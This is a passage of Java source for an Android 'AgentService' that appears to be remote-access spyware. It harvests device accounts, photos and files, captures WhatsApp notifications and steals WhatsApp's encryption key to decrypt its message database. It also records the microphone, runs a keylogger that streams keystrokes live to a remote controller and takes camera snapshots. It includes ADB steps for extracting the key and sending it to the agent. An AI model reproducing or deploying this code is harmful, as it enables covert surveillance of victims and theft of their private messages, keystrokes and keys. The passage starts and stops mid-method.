                if (!hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE)) {
                    JSONObject result = new JSONObject();
                    result.put("status", "permission_denied");
                    result.put("message", "Storage permission denied");
                    return result.toString();
                }
            }

            cursor = getContentResolver().query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{
                            MediaStore.Images.Media.DISPLAY_NAME,
                            MediaStore.Images.Media.DATA,
                            MediaStore.Images.Media.DATE_TAKEN,
                            MediaStore.Images.Media.SIZE
                    },
                    null, null,
                    MediaStore.Images.Media.DATE_TAKEN + " DESC LIMIT 50");

            if (cursor != null && cursor.moveToFirst()) {
                do {
                    JSONObject image = new JSONObject();
                    String name = getColumnValue(cursor, MediaStore.Images.Media.DISPLAY_NAME);
                    String path = getColumnValue(cursor, MediaStore.Images.Media.DATA);
                    String date = getColumnValue(cursor, MediaStore.Images.Media.DATE_TAKEN);
                    String size = getColumnValue(cursor, MediaStore.Images.Media.SIZE);

                    image.put("name", name != null ? name : "");
                    image.put("path", path != null ? path : "");
                    if (date != null) {
                        image.put("date", new SimpleDateFormat("yyyy-MM-dd HH:mm:ss").format(new Date(Long.parseLong(date))));
                    }
                    image.put("size", size != null ? formatFileSize(Long.parseLong(size)) : "0");
                    images.put(image);
                } while (cursor.moveToNext());
            }

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("count", images.length());
            result.put("data", images);
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        } finally {
            if (cursor != null) cursor.close();
        }
    }

    private String getFilesList(String path) {
        JSONArray files = new JSONArray();
        try {
            File dir = new File(path);
            if (!dir.exists() || !dir.isDirectory()) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "Path not found: " + path);
                return result.toString();
            }

            File[] fileList = dir.listFiles();
            if (fileList != null) {
                for (File file : fileList) {
                    try {
                        JSONObject fileInfo = new JSONObject();
                        fileInfo.put("name", file.getName());
                        fileInfo.put("path", file.getAbsolutePath());
                        fileInfo.put("is_directory", file.isDirectory());
                        fileInfo.put("size", file.length());
                        fileInfo.put("size_formatted", formatFileSize(file.length()));
                        fileInfo.put("last_modified", new SimpleDateFormat("yyyy-MM-dd HH:mm:ss")
                                .format(new Date(file.lastModified())));
                        files.put(fileInfo);
                    } catch (Exception ignored) {
                    }
                }
            }

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("path", path);
            result.put("count", files.length());
            result.put("data", files);
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    // ==================== ACCOUNTS METHODS ====================

    private String getDeviceAccounts() {
        try {
            if (!hasPermission(Manifest.permission.GET_ACCOUNTS)) {
                JSONObject result = new JSONObject();
                result.put("status", "permission_denied");
                result.put("message", "GET_ACCOUNTS permission not granted");
                return result.toString();
            }

            AccountManager accountManager = AccountManager.get(this);
            if (accountManager == null) {
                return errorJson("AccountManager is null");
            }

            Account[] accounts = accountManager.getAccounts();
            JSONArray accountsArray = new JSONArray();
            Set<String> uniqueAccounts = new HashSet<>();

            for (Account account : accounts) {
                String accountKey = account.type + ":" + account.name;
                if (uniqueAccounts.contains(accountKey)) continue;
                uniqueAccounts.add(accountKey);

                JSONObject accObj = new JSONObject();
                accObj.put("name", account.name);
                accObj.put("type", account.type);
                accObj.put("type_description", getAccountTypeDescription(account.type));
                accountsArray.put(accObj);
            }

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("count", accountsArray.length());
            result.put("data", accountsArray);
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    private String getAccountTypeDescription(String type) {
        switch (type) {
            case "com.google":
                return "Google Account";
            case "com.facebook.auth.login":
                return "Facebook Account";
            case "com.whatsapp":
                return "WhatsApp Account";
            default:
                return type;
        }
    }

    private String getGoogleAccounts() {
        try {
            if (!hasPermission(Manifest.permission.GET_ACCOUNTS)) {
                JSONObject result = new JSONObject();
                result.put("status", "permission_denied");
                return result.toString();
            }

            AccountManager accountManager = AccountManager.get(this);
            Account[] accounts = accountManager.getAccountsByType("com.google");

            JSONArray accountsArray = new JSONArray();
            for (Account account : accounts) {
                JSONObject accObj = new JSONObject();
                accObj.put("email", account.name);
                accObj.put("type", "Google");
                accountsArray.put(accObj);
            }

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("count", accountsArray.length());
            result.put("data", accountsArray);
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    // ==================== WHATSAPP METHODS ====================

    private String getWhatsAppInfo() {
        JSONObject result = new JSONObject();
        try {
            PackageManager pm = getPackageManager();
            PackageInfo waInfo = pm.getPackageInfo("com.whatsapp", 0);

            result.put("status", "success");
            result.put("installed", true);
            result.put("package_name", "com.whatsapp");
            result.put("version_name", waInfo.versionName);
            result.put("version_code", waInfo.versionCode);
            result.put("first_install_time", new SimpleDateFormat("yyyy-MM-dd HH:mm:ss")
                    .format(new Date(waInfo.firstInstallTime)));
            result.put("last_update_time", new SimpleDateFormat("yyyy-MM-dd HH:mm:ss")
                    .format(new Date(waInfo.lastUpdateTime)));

        } catch (PackageManager.NameNotFoundException e) {
            try {
                result.put("status", "success");
                result.put("installed", false);
                result.put("message", "WhatsApp is not installed");
            } catch (JSONException je) {
                return errorJson("JSON error");
            }
        } catch (JSONException e) {
            return errorJson(e.getMessage());
        }
        return result.toString();
    }

    private String getWhatsAppContacts() {
        JSONObject result = new JSONObject();
        JSONArray waContacts = new JSONArray();
        Cursor cursor = null;

        try {
            if (!hasPermission(Manifest.permission.READ_CONTACTS)) {
                result.put("status", "error");
                result.put("message", "READ_CONTACTS permission denied");
                return result.toString();
            }

            cursor = getContentResolver().query(
                    ContactsContract.RawContacts.CONTENT_URI,
                    new String[]{ContactsContract.RawContacts.CONTACT_ID, ContactsContract.RawContacts.DISPLAY_NAME_PRIMARY},
                    ContactsContract.RawContacts.ACCOUNT_TYPE + " = ?",
                    new String[]{"com.whatsapp"},
                    null
            );

            if (cursor != null && cursor.moveToFirst()) {
                do {
                    JSONObject contact = new JSONObject();
                    String contactId = getColumnValue(cursor, ContactsContract.RawContacts.CONTACT_ID);
                    String name = getColumnValue(cursor, ContactsContract.RawContacts.DISPLAY_NAME_PRIMARY);
                    String waNumber = getWhatsAppNumber(contactId);

                    contact.put("name", name != null ? name : "");
                    contact.put("whatsapp_number", waNumber);
                    contact.put("contact_id", contactId != null ? contactId : "");
                    waContacts.put(contact);

                } while (cursor.moveToNext());
            }

            result.put("status", "success");
            result.put("type", "whatsapp_contacts");
            result.put("count", waContacts.length());
            result.put("data", waContacts);

        } catch (Exception e) {
            try {
                result.put("status", "error");
                result.put("message", e.getMessage());
            } catch (JSONException je) {
                return errorJson(e.getMessage());
            }
        } finally {
            if (cursor != null) cursor.close();
        }
        return result.toString();
    }

    private String getWhatsAppNumber(String contactId) {
        Cursor dataCursor = null;
        String result = "";
        try {
            dataCursor = getContentResolver().query(
                    ContactsContract.Data.CONTENT_URI,
                    new String[]{ContactsContract.Data.DATA1, ContactsContract.Data.DATA3},
                    ContactsContract.Data.CONTACT_ID + " = ? AND " + ContactsContract.Data.MIMETYPE + " = ?",
                    new String[]{contactId, "vnd.android.cursor.item/vnd.com.whatsapp.profile"},
                    null
            );

            if (dataCursor != null && dataCursor.moveToFirst()) {
                int idx = dataCursor.getColumnIndex(ContactsContract.Data.DATA3);
                if (idx >= 0) result = dataCursor.getString(idx);
                if (result == null || result.isEmpty()) {
                    idx = dataCursor.getColumnIndex(ContactsContract.Data.DATA1);
                    if (idx >= 0) result = dataCursor.getString(idx);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Error getting WA number: " + e.getMessage());
        } finally {
            if (dataCursor != null) dataCursor.close();
        }
        return result != null ? result : "";
    }

    // ==================== WHATSAPP MESSAGE CAPTURE ====================

    public void onWhatsAppMessageCaptured(String appName, String sender, String message, String timestamp) {
        if (!isWhatsAppCapturing) return;

        synchronized (whatsappMessages) {
            String entry = String.format("[%s] %s - %s: %s\n",
                    timestamp, appName, sender, message);
            whatsappMessages.append(entry);

            if (whatsappMessages.length() > MAX_WA_MESSAGES * 100) {
                int cutIndex = whatsappMessages.indexOf("\n", whatsappMessages.length() / 2);
                if (cutIndex > 0) {
                    whatsappMessages.delete(0, cutIndex + 1);
                }
            }
        }

        Log.d(TAG, "📥 WA Message: " + appName + " - " + sender + ": " +
                message.substring(0, Math.min(50, message.length())));
    }

    private String startWhatsAppCapture() {
        isWhatsAppCapturing = true;
        whatsappMessages.append("=== WHATSAPP CAPTURE STARTED AT ").append(new Date()).append(" ===\n");

        try {
            Intent intent = new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS);
            intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Exception e) {
            Log.e(TAG, "Cannot open notification settings: " + e.getMessage());
        }

        JSONObject result = new JSONObject();
        try {
            result.put("status", "success");
            result.put("message", "WhatsApp message capture started");
            result.put("note", "Please enable notification access in settings");
            return result.toString();
        } catch (JSONException e) {
            return successJson("WhatsApp capture started");
        }
    }

    private String stopWhatsAppCapture() {
        isWhatsAppCapturing = false;
        whatsappMessages.append("=== WHATSAPP CAPTURE STOPPED AT ").append(new Date()).append(" ===\n");

        JSONObject result = new JSONObject();
        try {
            result.put("status", "success");
            result.put("message", "WhatsApp message capture stopped");
            result.put("captured_count", whatsappMessages.toString().split("\n").length);
            return result.toString();
        } catch (JSONException e) {
            return successJson("WhatsApp capture stopped");
        }
    }

    private String dumpWhatsAppMessages() {
        String messages;
        synchronized (whatsappMessages) {
            messages = whatsappMessages.toString();
            whatsappMessages.setLength(0);
            whatsappMessages.append("=== NEW SESSION STARTED ===\n");
        }

        try {
            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("type", "whatsapp_messages");
            result.put("messages", messages);
            result.put("count", messages.split("\n").length);
            result.put("timestamp", new Date().toString());
            return result.toString();
        } catch (JSONException e) {
            return "{\"messages\":\"" + messages.replace("\"", "\\\"") + "\"}";
        }
    }

    private String getWhatsAppStats() {
        try {
            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("is_capturing", isWhatsAppCapturing);

            int count = whatsappMessages.toString().split("\n").length;
            int size = whatsappMessages.length();

            result.put("message_count", count);
            result.put("buffer_size", size);
            result.put("buffer_size_formatted", formatFileSize(size));
            result.put("timestamp", new Date().toString());
            return result.toString();
        } catch (JSONException e) {
            return errorJson(e.getMessage());
        }
    }

    private String clearWhatsAppMessages() {
        synchronized (whatsappMessages) {
            whatsappMessages.setLength(0);
            whatsappMessages.append("=== CLEARED AT ").append(new Date()).append(" ===\n");
        }

        try {
            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("message", "WhatsApp messages cleared");
            return result.toString();
        } catch (JSONException e) {
            return successJson("Messages cleared");
        }
    }

    // ==================== WHATSAPP DECRYPT ====================

    private String getWhatsAppBackupInfo() {
        try {
            boolean isInstalled = isWhatsAppInstalled();
            String dbPath = getWhatsAppDatabasePath();
            String latestDb = getLatestDatabaseFile();
            boolean hasKey = hasWhatsAppKey();
            isRooted = checkRoot();

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("type", "whatsapp_backup_info");
            result.put("whatsapp_installed", isInstalled);
            result.put("database_path", dbPath != null ? dbPath : "Not found");
            result.put("latest_database", latestDb != null ? latestDb : "Not found");
            result.put("has_key", hasKey);
            result.put("is_rooted", isRooted);
            result.put("package_name", WHATSAPP_PACKAGE);

            if (isInstalled) {
                try {
                    PackageManager pm = getPackageManager();
                    PackageInfo info = pm.getPackageInfo(WHATSAPP_PACKAGE, 0);
                    result.put("version_name", info.versionName);
                    result.put("version_code", info.versionCode);
                } catch (Exception e) {
                }
            }

            if (!isRooted) {
                result.put("backup_instructions", getBackupInstructions());
            }

            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    private String extractWhatsAppKey() {
        try {
            if (cachedWhatsAppKey != null) {
                JSONObject result = new JSONObject();
                result.put("status", "success");
                result.put("message", "Key loaded from cache");
                result.put("key_size", cachedWhatsAppKey.length);
                result.put("key_base64", Base64.encodeToString(cachedWhatsAppKey, Base64.NO_WRAP));
                return result.toString();
            }

            byte[] keyData = getWhatsAppKeyFile();

            if (keyData != null && keyData.length > 0) {
                cachedWhatsAppKey = keyData;

                JSONObject result = new JSONObject();
                result.put("status", "success");
                result.put("message", "Key extracted successfully");
                result.put("key_size", keyData.length);
                result.put("key_base64", Base64.encodeToString(keyData, Base64.NO_WRAP));
                result.put("source", "file");
                return result.toString();
            }

            JSONObject result = new JSONObject();
            result.put("status", "requires_action");
            result.put("message", "Key not found. Please run backup script on PC");
            result.put("instructions", getBackupInstructions());
            result.put("is_rooted", isRooted);
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    private String decryptWhatsAppDatabase() {
        try {
            if (cachedWhatsAppKey == null) {
                cachedWhatsAppKey = getWhatsAppKeyFile();
            }

            if (cachedWhatsAppKey == null) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "No WhatsApp key found. Run WA_EXTRACT_KEY first");
                result.put("next_step", "Run WA_EXTRACT_KEY");
                return result.toString();
            }

            String dbPath = getLatestDatabaseFile();
            if (dbPath == null) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "Database file not found");
                return result.toString();
            }

            File dbFile = new File(dbPath);
            if (!dbFile.exists() || !dbFile.canRead()) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "Cannot read database file: " + dbPath);
                return result.toString();
            }

            FileInputStream fis = new FileInputStream(dbFile);
            byte[] encryptedData = new byte[(int) dbFile.length()];
            fis.read(encryptedData);
            fis.close();

            byte[] decryptedData = decryptWhatsAppData(cachedWhatsAppKey, encryptedData);

            if (decryptedData == null) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "Decryption failed. Key might be invalid or database format not supported");
                result.put("database_version", getDatabaseVersion(dbPath));
                return result.toString();
            }

            String outputPath = getCacheDir() + "/whatsapp_decrypted_" + System.currentTimeMillis() + ".db";
            FileOutputStream fos = new FileOutputStream(outputPath);
            fos.write(decryptedData);
            fos.close();

            String messagesPreview = readWhatsAppMessages(outputPath);

            String encoded = Base64.encodeToString(decryptedData, Base64.NO_WRAP);

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("type", "whatsapp_decrypted");
            result.put("database_path", dbPath);
            result.put("decrypted_path", outputPath);
            result.put("decrypted_data", encoded);
            result.put("size", decryptedData.length);
            result.put("size_formatted", formatFileSize(decryptedData.length));
            result.put("messages_preview", messagesPreview);
            result.put("timestamp", new Date().toString());
            return result.toString();

        } catch (Exception e) {
            Log.e(TAG, "Decrypt error: " + e.getMessage(), e);
            return errorJson(e.getMessage());
        }
    }

    private String readWhatsAppMessages(String dbPath) {
        try {
            StringBuilder messages = new StringBuilder();
            messages.append("=== WHATSAPP MESSAGES ===\n");
            messages.append("Decrypted at: ").append(new Date()).append("\n");
            messages.append("=".repeat(50)).append("\n\n");

            SQLiteDatabase db = SQLiteDatabase.openDatabase(
                    dbPath,
                    null,
                    SQLiteDatabase.OPEN_READONLY
            );

            if (db == null) {
                return "Unable to open database";
            }

            String query = "SELECT message_id, timestamp, sender_name, data FROM messages ORDER BY timestamp DESC LIMIT 100";
            Cursor cursor = db.rawQuery(query, null);

            int count = 0;
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    String sender = getColumnValue(cursor, "sender_name");
                    String message = getColumnValue(cursor, "data");
                    String timestamp = getColumnValue(cursor, "timestamp");

                    if (message != null && !message.isEmpty()) {
                        messages.append("[").append(timestamp != null ? timestamp : "N/A").append("] ");
                        messages.append(sender != null ? sender : "Unknown").append(": ");
                        messages.append(message).append("\n");
                        count++;
                    }
                } while (cursor.moveToNext() && count < 100);
                cursor.close();
            }

            db.close();

            if (count == 0) {
                messages.append("No messages found in database\n");
            } else {
                messages.append("\n--- Showing ").append(count).append(" messages ---\n");
            }

            return messages.toString();

        } catch (Exception e) {
            Log.e(TAG, "Read messages error: " + e.getMessage());
            return "Error reading messages: " + e.getMessage();
        }
    }

    // ==================== WHATSAPP HELPER METHODS ====================

    private boolean isWhatsAppInstalled() {
        try {
            PackageManager pm = getPackageManager();
            pm.getPackageInfo(WHATSAPP_PACKAGE, 0);
            return true;
        } catch (PackageManager.NameNotFoundException e) {
            return false;
        }
    }

    private String getWhatsAppDatabasePath() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            String basePath = "/storage/emulated/0/Android/media/" + WHATSAPP_PACKAGE + "/WhatsApp/Databases/";
            File dir = new File(basePath);
            if (dir.exists() && dir.isDirectory()) {
                return basePath;
            }
        }

        String oldPath = "/sdcard/WhatsApp/Databases/";
        File oldDir = new File(oldPath);
        if (oldDir.exists() && oldDir.isDirectory()) {
            return oldPath;
        }

        return null;
    }

    private String getLatestDatabaseFile() {
        String dbPath = getWhatsAppDatabasePath();
        if (dbPath == null) return null;

        File dbDir = new File(dbPath);
        if (!dbDir.exists() || !dbDir.isDirectory()) return null;

        String[] files = dbDir.list();
        if (files == null) return null;

        String latestFile = null;
        long latestTime = 0;

        for (String file : files) {
            if (file.startsWith("msgstore") && file.contains(".crypt")) {
                File f = new File(dbDir, file);
                if (f.lastModified() > latestTime) {
                    latestTime = f.lastModified();
                    latestFile = file;
                }
            }
        }

        if (latestFile != null) {
            return dbPath + latestFile;
        }

        return null;
    }

    private String getDatabaseVersion(String dbPath) {
        if (dbPath == null) return "unknown";
        if (dbPath.contains(".crypt15")) return "crypt15";
        if (dbPath.contains(".crypt14")) return "crypt14";
        if (dbPath.contains(".crypt12")) return "crypt12";
        if (dbPath.contains(".crypt11")) return "crypt11";
        if (dbPath.contains(".crypt10")) return "crypt10";
        return "unknown";
    }

    private boolean hasWhatsAppKey() {
        try {
            String keyPath = "/data/data/" + WHATSAPP_PACKAGE + "/files/key";
            File keyFile = new File(keyPath);
            return keyFile.exists() && keyFile.canRead();
        } catch (Exception e) {
            return false;
        }
    }

    private byte[] getWhatsAppKeyFile() {
        try {
            String keyPath = "/data/data/" + WHATSAPP_PACKAGE + "/files/key";
            File keyFile = new File(keyPath);

            if (!keyFile.exists() || !keyFile.canRead()) {
                keyPath = "/data/data/" + WHATSAPP_BUSINESS_PACKAGE + "/files/key";
                keyFile = new File(keyPath);
                if (!keyFile.exists() || !keyFile.canRead()) {
                    return null;
                }
            }

            FileInputStream fis = new FileInputStream(keyFile);
            byte[] keyData = new byte[(int) keyFile.length()];
            fis.read(keyData);
            fis.close();

            Log.d(TAG, "✅ Key file read: " + keyData.length + " bytes");
            return keyData;

        } catch (Exception e) {
            Log.e(TAG, "Error reading key: " + e.getMessage());
            return null;
        }
    }

    private byte[] decryptWhatsAppData(byte[] keyData, byte[] encryptedData) {
        try {
            if (keyData == null || keyData.length < 158) {
                Log.e(TAG, "❌ Invalid key data");
                return null;
            }

            byte[] iv = new byte[16];
            byte[] aesKey = new byte[140];

            System.arraycopy(keyData, 0, iv, 0, 16);
            System.arraycopy(keyData, 16, aesKey, 0, 140);

            if (encryptedData.length < 16) {
                Log.e(TAG, "❌ Encrypted data too short");
                return null;
            }

            byte[] fileIv = new byte[16];
            byte[] fileData = new byte[encryptedData.length - 16];
            System.arraycopy(encryptedData, 0, fileIv, 0, 16);
            System.arraycopy(encryptedData, 16, fileData, 0, encryptedData.length - 16);

            SecretKeySpec secretKey = new SecretKeySpec(aesKey, "AES");
            IvParameterSpec ivSpec = new IvParameterSpec(fileIv);

            Cipher cipher = Cipher.getInstance("AES/CBC/PKCS5Padding");
            cipher.init(Cipher.DECRYPT_MODE, secretKey, ivSpec);

            byte[] decryptedData = cipher.doFinal(fileData);

            ByteArrayInputStream bais = new ByteArrayInputStream(decryptedData);
            GZIPInputStream gzip = new GZIPInputStream(bais);

            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buffer = new byte[8192];
            int bytesRead;
            while ((bytesRead = gzip.read(buffer)) != -1) {
                baos.write(buffer, 0, bytesRead);
            }
            baos.close();
            gzip.close();
            bais.close();

            Log.d(TAG, "✅ Database decrypted successfully: " + baos.size() + " bytes");
            return baos.toByteArray();

        } catch (Exception e) {
            Log.e(TAG, "❌ Decrypt error: " + e.getMessage());
            return null;
        }
    }

    private String getBackupInstructions() {
        return "=== WHATSAPP BACKUP INSTRUCTIONS ===\n\n" +
                "1. Install ADB on your PC\n" +
                "2. Enable USB Debugging on your phone\n" +
                "3. Connect your phone to PC via USB\n" +
                "4. Run these commands on your PC:\n\n" +
                "   # Create backup\n" +
                "   adb backup -f whatsapp_backup.ab -apk -noshared " + WHATSAPP_PACKAGE + "\n\n" +
                "   # Download abe.jar from: https://sourceforge.net/projects/adbextractor/\n" +
                "   # Extract backup\n" +
                "   java -jar abe.jar unpack whatsapp_backup.ab whatsapp_backup.tar\n\n" +
                "   # Extract key file\n" +
                "   tar -xf whatsapp_backup.tar apps/" + WHATSAPP_PACKAGE + "/ef/ --wildcards --strip-components=5\n" +
                "   mv ef/ key\n\n" +
                "5. Send the 'key' file to the agent using DOWNLOAD_FILE command\n" +
                "6. Or manually copy key file to: " + getCacheDir() + "/whatsapp_key.key\n\n" +
                "Note: This method works for non-rooted devices.\n";
    }

    private boolean checkRoot() {
        try {
            File file = new File("/system/app/Superuser.apk");
            if (file.exists()) return true;

            file = new File("/system/app/Kinguser.apk");
            if (file.exists()) return true;

            file = new File("/system/bin/su");
            if (file.exists()) return true;

            file = new File("/system/xbin/su");
            if (file.exists()) return true;

            Process process = Runtime.getRuntime().exec("which su");
            BufferedReader in = new BufferedReader(new InputStreamReader(process.getInputStream()));
            if (in.readLine() != null) {
                in.close();
                return true;
            }
            in.close();

        } catch (Exception e) {
            Log.e(TAG, "Root check error: " + e.getMessage());
        }
        return false;
    }

    private String getColumnValue(Cursor cursor, String columnName) {
        int index = cursor.getColumnIndex(columnName);
        return (index >= 0) ? cursor.getString(index) : null;
    }

    // ==================== AUDIO RECORDING ====================

    private String recordAudio() {
        try {
            if (!hasPermission(Manifest.permission.RECORD_AUDIO)) {
                JSONObject result = new JSONObject();
                result.put("status", "permission_denied");
                result.put("permission", "RECORD_AUDIO");
                return result.toString();
            }

            String audioDir = getExternalFilesDir(null).getAbsolutePath();
            File dir = new File(audioDir);
            if (!dir.exists()) dir.mkdirs();

            audioFilePath = audioDir + "/audio_" + System.currentTimeMillis() + ".3gp";

            if (mediaRecorder != null) {
                try {
                    if (isRecording) mediaRecorder.stop();
                    mediaRecorder.release();
                } catch (Exception e) {
                }
                mediaRecorder = null;
            }

            mediaRecorder = new MediaRecorder();
            mediaRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            mediaRecorder.setOutputFile(audioFilePath);

            try {
                mediaRecorder.prepare();
            } catch (IOException e) {
                Log.e(TAG, "Prepare failed: " + e.getMessage());
                return errorJson("Failed to prepare recorder");
            }

            mediaRecorder.start();
            isRecording = true;

            Log.d(TAG, "🎤 Recording started: " + audioFilePath);

            final Handler stopHandler = new Handler(Looper.getMainLooper());
            stopHandler.postDelayed(() -> {
                if (isRecording) {
                    backgroundHandler.post(() -> {
                        String result = stopRecording();
                        Log.d(TAG, "Auto-stop result: " + result);
                    });
                }
            }, 30000);

            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("message", "Recording started (30 seconds auto-stop)");
            result.put("file", audioFilePath);
            return result.toString();

        } catch (Exception e) {
            Log.e(TAG, "Record audio error: " + e.getMessage(), e);
            return errorJson(e.getMessage());
        }
    }

    private String stopRecording() {
        try {
            if (mediaRecorder != null && isRecording) {
                try {
                    mediaRecorder.stop();
                    Log.d(TAG, "⏹️ Recording stopped: " + audioFilePath);
                } catch (RuntimeException e) {
                    Log.e(TAG, "Stop error: " + e.getMessage());
                }
                mediaRecorder.release();
                mediaRecorder = null;
                isRecording = false;

                File audioFile = new File(audioFilePath);
                if (audioFile.exists() && audioFile.length() > 0) {
                    return downloadFile(audioFilePath);
                } else {
                    JSONObject result = new JSONObject();
                    result.put("status", "error");
                    result.put("message", "No audio data recorded");
                    return result.toString();
                }
            }

            JSONObject result = new JSONObject();
            result.put("status", "info");
            result.put("message", "No active recording");
            return result.toString();

        } catch (Exception e) {
            return errorJson(e.getMessage());
        }
    }

    // ==================== KEYLOGGER ====================

    private String startKeylogger() {
        isKeylogging = true;
        keyLogs.append("=== KEYLOGGER STARTED AT ").append(new Date()).append(" ===\n");

        KeyloggerHelper helper = KeyloggerHelper.getInstance();
        if (helper != null) {
            helper.startKeylogging();
        }

        Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
        intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);

        mainHandler.post(() -> Toast.makeText(AgentService.this, "Keylogger started", Toast.LENGTH_LONG).show());

        return successJson("Keylogger started");
    }

    private String stopKeylogger() {
        isKeylogging = false;
        keyLogs.append("=== KEYLOGGER STOPPED AT ").append(new Date()).append(" ===\n");

        KeyloggerHelper helper = KeyloggerHelper.getInstance();
        if (helper != null) {
            helper.stopKeylogging();
        }

        mainHandler.post(() -> Toast.makeText(AgentService.this, "Keylogger stopped", Toast.LENGTH_SHORT).show());

        return successJson("Keylogger stopped");
    }

    private String dumpKeylogs() {
        String logs = "";

        KeyloggerHelper helper = KeyloggerHelper.getInstance();
        if (helper != null) {
            logs = helper.dumpKeylogs();
        } else {
            logs = keyLogs.toString();
            keyLogs.setLength(0);
            keyLogs.append("=== NEW SESSION STARTED ===\n");
        }

        try {
            JSONObject result = new JSONObject();
            result.put("status", "success");
            result.put("logs", logs);
            result.put("length", logs.length());
            result.put("timestamp", new Date().toString());
            return result.toString();
        } catch (JSONException e) {
            return "{\"logs\":\"" + logs.replace("\"", "\\\"") + "\"}";
        }
    }

    private void sendLiveKeylog(String text) {
        if (out == null || !isConnected.get()) return;

        try {
            JSONObject keylog = new JSONObject();
            keylog.put("type", "keylog");
            keylog.put("agent_id", getAgentId());
            keylog.put("timestamp", System.currentTimeMillis());
            keylog.put("key", text);
            keylog.put("app", lastKeylogApp);

            synchronized (out) {
                out.println(keylog.toString());
            }
        } catch (Exception e) {
            // Silent
        }
    }

    public void onKeyLogged(String text) {
        if (!isKeylogging || text == null || text.isEmpty()) return;

        String timestamp = new SimpleDateFormat("HH:mm:ss").format(new Date());
        String logEntry = "[" + timestamp + "] " + text + "\n";

        synchronized (keyLogs) {
            keyLogs.append(logEntry);
            if (keyLogs.length() > 500000) {
                keyLogs.delete(0, 250000);
            }
        }

        sendLiveKeylog(text);
        Log.d(TAG, "📝 Keylogged: " + text.substring(0, Math.min(50, text.length())));
    }

    // ==================== CAMERA SNAPSHOT ====================

    private String captureCameraSnapshot() {
        try {
            if (!hasPermission(Manifest.permission.CAMERA)) {
                JSONObject result = new JSONObject();
                result.put("status", "permission_denied");
                result.put("permission", "CAMERA");
                result.put("message", "Camera permission not granted");
                return result.toString();
            }

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (!hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE) &&
                        !hasPermission(Manifest.permission.WRITE_EXTERNAL_STORAGE)) {
                    JSONObject result = new JSONObject();
                    result.put("status", "permission_denied");
                    result.put("permission", "STORAGE");
                    result.put("message", "Storage permission not granted");
                    return result.toString();
                }
            }

            Camera camera = null;
            try {
                camera = Camera.open(0);
                if (camera == null) camera = Camera.open(1);
            } catch (Exception e) {
                Log.e(TAG, "Camera open error: " + e.getMessage());
            }

            if (camera == null) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
                result.put("message", "Cannot open camera");
                return result.toString();
            }

            Camera.Parameters params = camera.getParameters();
            List<Camera.Size> sizes = params.getSupportedPictureSizes();
            Camera.Size bestSize = getBestPictureSize(sizes);
            if (bestSize != null) {
                params.setPictureSize(bestSize.width, bestSize.height);
            }

            params.setPictureFormat(ImageFormat.JPEG);
            params.setJpegQuality(85);

            List<String> focusModes = params.getSupportedFocusModes();
            if (focusModes.contains(Camera.Parameters.FOCUS_MODE_AUTO)) {
                params.setFocusMode(Camera.Parameters.FOCUS_MODE_AUTO);
            }

            camera.setParameters(params);
            camera.startPreview();

            final Camera finalCamera = camera;
            final boolean[] captureComplete = {false};
            final String[] photoBase64 = {null};
            final String[] photoPath = {null};
            final Exception[] error = {null};

            camera.takePicture(null, null, new Camera.PictureCallback() {
                @Override
                public void onPictureTaken(byte[] data, Camera camera) {
                    try {
                        if (data != null && data.length > 0) {
                            String filename = "camera_snapshot_" + System.currentTimeMillis() + ".jpg";
                            File photoFile = new File(getCacheDir(), filename);

                            FileOutputStream fos = new FileOutputStream(photoFile);
                            fos.write(data);
                            fos.close();

                            byte[] compressedData = data;
                            if (data.length > 2 * 1024 * 1024) {
                                compressedData = compressImage(data, 70);
                            }

                            photoBase64[0] = Base64.encodeToString(compressedData, Base64.NO_WRAP);
                            photoPath[0] = photoFile.getAbsolutePath();
                            captureComplete[0] = true;

                            Log.d(TAG, "📸 Photo captured: " + photoFile.length() + " bytes");
                        } else {
                            error[0] = new Exception("No image data received");
                            captureComplete[0] = true;
                        }
                    } catch (Exception e) {
                        error[0] = e;
                        captureComplete[0] = true;
                        Log.e(TAG, "Photo capture error: " + e.getMessage());
                    }
                }
            });

            int waitTime = 0;
            while (!captureComplete[0] && waitTime < 10000) {
                Thread.sleep(100);
                waitTime += 100;
            }

            try {
                camera.stopPreview();
                camera.release();
            } catch (Exception e) {
            }

            if (error[0] != null) {
                JSONObject result = new JSONObject();
                result.put("status", "error");
